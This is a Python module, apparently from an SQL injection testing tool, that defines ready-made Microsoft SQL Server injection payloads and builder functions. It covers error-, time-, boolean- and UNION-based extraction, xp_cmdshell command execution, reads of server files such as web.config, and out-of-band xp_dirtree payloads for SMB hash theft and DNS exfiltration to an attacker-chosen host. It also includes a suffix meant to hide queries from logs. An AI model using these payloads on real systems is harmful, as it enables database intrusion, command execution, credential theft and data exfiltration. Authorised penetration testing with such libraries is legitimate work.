"""Microsoft SQL Server (MSSQL) specific SQL injection payloads."""

from typing import List, Dict


class MSSQLPayloads:
    """MSSQL-specific SQL injection payloads and techniques."""

    # MSSQL-specific error-based payloads
    ERROR_BASED = [
        # CONVERT technique
        "' AND 1337=CONVERT(INT,(SELECT '~'+(SELECT @@version)+'~'))-- -",
        "' AND 1337=CONVERT(INT,(SELECT '~'+(SELECT user)+'~'))-- -",
        "' AND 1337=CONVERT(INT,(SELECT '~'+(SELECT DB_NAME())+'~'))-- -",
        "' AND 1337=CONVERT(INT,(SELECT '~'+(SELECT HOST_NAME())+'~'))-- -",

        # IN technique
        "' AND 1337 IN (SELECT ('~'+(SELECT @@version)+'~'))-- -",
        "' AND 1337 IN (SELECT ('~'+(SELECT user)+'~'))-- -",
        "' AND 1337 IN (SELECT ('~'+(SELECT DB_NAME())+'~'))-- -",

        # CAST technique
        "' AND 1=CAST((SELECT @@version) AS INT)-- -",
        "' AND 1=CAST((SELECT user) AS INT)-- -",
        "' AND 1=CAST((SELECT DB_NAME()) AS INT)-- -",

        # Numeric context
        " AND 1337=CONVERT(INT,(SELECT '~'+(SELECT @@version)+'~'))-- -",
        " AND 1=CAST((SELECT @@version) AS INT)-- -",

        # Double context
        "') AND 1337=CONVERT(INT,(SELECT @@version))-- -",
        '") AND 1337=CONVERT(INT,(SELECT @@version))-- -',
    ]

    # MSSQL time-based payloads (WAITFOR DELAY)
    TIME_BASED = [
        # String context
        "'; WAITFOR DELAY '0:0:5'-- -",
        "'; WAITFOR DELAY '0:0:5'--",
        "' WAITFOR DELAY '0:0:5'-- -",
        "'; IF(1=1) WAITFOR DELAY '0:0:5'-- -",
        "' IF 1=1 WAITFOR DELAY '0:0:5'-- -",

        # Numeric context
        "; WAITFOR DELAY '0:0:5'-- -",
        ";WAITFOR DELAY '0:0:5'--",
        " WAITFOR DELAY '0:0:5'-- -",
        "1; WAITFOR DELAY '0:0:5'-- -",
        "1; IF(1=1) WAITFOR DELAY '0:0:5'-- -",

        # Parentheses variations
        "'); WAITFOR DELAY '0:0:5'-- -",
        "')); WAITFOR DELAY '0:0:5'-- -",
        "\"); WAITFOR DELAY '0:0:5'-- -",

        # Conditional time-based
        "'; IF (1=1) WAITFOR DELAY '0:0:5' ELSE WAITFOR DELAY '0:0:0'-- -",
        "' IF 1=1 WAITFOR DELAY '0:0:5' ELSE WAITFOR DELAY '0:0:0'-- -",

        # Without semicolon
        "' WAITFOR DELAY '0:0:5'-- -",
        " AND 1=1 WAITFOR DELAY '0:0:5'-- -",
    ]

    # MSSQL boolean-based payloads
    BOOLEAN_BASED = [
        {"true": "' AND 1=1-- -", "false": "' AND 1=2-- -"},
        {"true": "' AND 'a'='a'-- -", "false": "' AND 'a'='b'-- -"},
        {"true": " AND 1=1-- -", "false": " AND 1=2-- -"},
        {"true": "' AND LEN('a')=1-- -", "false": "' AND LEN('a')=2-- -"},
        {"true": "' AND ASCII('a')=97-- -", "false": "' AND ASCII('a')=98-- -"},
        {"true": "' AND ISNULL(NULL,1)=1-- -", "false": "' AND ISNULL(NULL,1)=2-- -"},
    ]

    # MSSQL UNION-based payloads
    UNION_BASED = [
        "' UNION SELECT NULL-- -",
        "' UNION SELECT NULL,NULL-- -",
        "' UNION SELECT NULL,NULL,NULL-- -",
        "' UNION SELECT NULL,NULL,NULL,NULL-- -",
        "' UNION SELECT NULL,NULL,NULL,NULL,NULL-- -",
        " UNION SELECT NULL-- -",
        " UNION SELECT NULL,NULL-- -",
        " UNION SELECT NULL,NULL,NULL-- -",
    ]

    # MSSQL stacked queries
    STACKED_QUERIES = [
        "'; SELECT 1-- -",
        "'; EXEC xp_cmdshell('whoami')-- -",
        "'; EXEC sp_configure 'show advanced options', 1; RECONFIGURE-- -",
        "; SELECT 1-- -",
        "'; INSERT INTO users VALUES('test','test')-- -",
    ]

    # MSSQL information extraction queries
    INFO_QUERIES = {
        'version': "SELECT @@version",
        'database': "SELECT DB_NAME()",
        'schema': "SELECT SCHEMA_NAME()",
        'hostname': "SELECT HOST_NAME()",
        'hostname_alt': "SELECT @@hostname",
        'servername': "SELECT @@SERVERNAME",
        'product_version': "SELECT SERVERPROPERTY('productversion')",
        'product_level': "SELECT SERVERPROPERTY('productlevel')",
        'edition': "SELECT SERVERPROPERTY('edition')",
        'user': "SELECT CURRENT_USER",
        'user_name': "SELECT user_name()",
        'system_user': "SELECT system_user",
        'user_simple': "SELECT user",
    }

    # MSSQL schema enumeration queries
    SCHEMA_QUERIES = {
        'databases': "SELECT name FROM master..sysdatabases",
        'databases_alt': "SELECT name FROM master.sys.databases",
        'tables': "SELECT name FROM {db}..sysobjects WHERE xtype='U'",
        'tables_info_schema': "SELECT table_name FROM information_schema.tables",
        'columns': "SELECT name FROM syscolumns WHERE id=(SELECT id FROM sysobjects WHERE name='{table}')",
        'columns_info_schema': "SELECT column_name FROM information_schema.columns WHERE table_name='{table}'",
    }

    # MSSQL privilege enumeration
    PRIVILEGE_QUERIES = {
        'is_sysadmin': "SELECT is_srvrolemember('sysadmin')",
        'is_serveradmin': "SELECT is_srvrolemember('serveradmin')",
        'is_dbcreator': "SELECT is_srvrolemember('dbcreator')",
        'my_permissions': "SELECT * FROM fn_my_permissions(NULL, 'SERVER')",
        'db_permissions': "SELECT * FROM fn_my_permissions(NULL, 'DATABASE')",
    }

    # MSSQL Out-of-Band payloads
    OOB_PAYLOADS = [
        # xp_dirtree (SMB hash theft)
        "'; EXEC xp_dirtree '\\\\{host}\\share'-- -",
        "; EXEC xp_dirtree '\\\\{host}\\share'-- -",

        # xp_fileexist
        "'; EXEC xp_fileexist '\\\\{host}\\share'-- -",

        # DNS exfiltration
        "' AND 1=1; EXEC master..xp_dirtree '\\\\{data}.{host}\\x'-- -",

        # fn_xe_file_target_read_file
        "' AND EXISTS(SELECT * FROM fn_xe_file_target_read_file('C:\\*.xel','\\\\{host}\\1.xem',null,null))-- -",
    ]

    # MSSQL file operations
    FILE_PAYLOADS = [
        # Read file using OPENROWSET
        "' UNION SELECT NULL,x,NULL FROM OpenRowset(BULK 'C:\\Windows\\win.ini',SINGLE_CLOB) R(x)-- -",
        "' UNION SELECT NULL,(SELECT x FROM OpenRowset(BULK 'C:\\inetpub\\wwwroot\\web.config',SINGLE_CLOB) R(x)),NULL-- -",
    ]

    # MSSQL command execution
    COMMAND_EXEC = [
        "'; EXEC xp_cmdshell 'whoami'-- -",
        "'; EXEC xp_cmdshell 'dir c:\\'-- -",
        "'; EXEC xp_cmdshell 'ping {host}'-- -",
        "'; EXEC master.dbo.xp_cmdshell 'cmd.exe /c whoami'-- -",
    ]

    # MSSQL OPSEC - hide from logs
    OPSEC_SUFFIX = "-- sp_password"

    # MSSQL comment variations
    COMMENTS = [
        "--",
        "-- -",
        "/**/",
        ";%00",
    ]

    @classmethod
    def get_error_payload(cls, query: str, technique: str = 'convert') -> str:
        """Build error-based extraction payload."""
        templates = {
            'convert': f"' AND 1337=CONVERT(INT,(SELECT '~'+({query})+'~'))-- -",
            'cast': f"' AND 1=CAST(({query}) AS INT)-- -",
            'in': f"' AND 1337 IN (SELECT ('~'+({query})+'~'))-- -",
        }
        return templates.get(technique, templates['convert'])

    @classmethod
    def get_time_payload(cls, condition: str, delay: int = 5) -> str:
        """Build conditional time-based payload."""
        return f"'; IF ({condition}) WAITFOR DELAY '0:0:{delay}'-- -"

    @classmethod
    def get_union_payload(cls, columns: int, position: int, query: str) -> str:
        """Build UNION-based extraction payload."""
        cols = ['NULL'] * columns
        cols[position] = f"({query})"
        return f"' UNION SELECT {','.join(cols)}-- -"

    @classmethod
    def get_blind_extraction_payload(cls, query: str, position: int, char: str) -> str:
        """Build boolean blind extraction payload."""
        return f"' AND SUBSTRING(({query}),{position},1)='{char}'-- -"

    @classmethod
    def get_oob_payload(cls, host: str, query: str = None) -> str:
        """Build OOB DNS exfiltration payload."""
        if query:
            return f"'; EXEC master..xp_dirtree '\\\\'+({query})+'.{host}\\x'-- -"
        return f"'; EXEC xp_dirtree '\\\\{host}\\share'-- -"
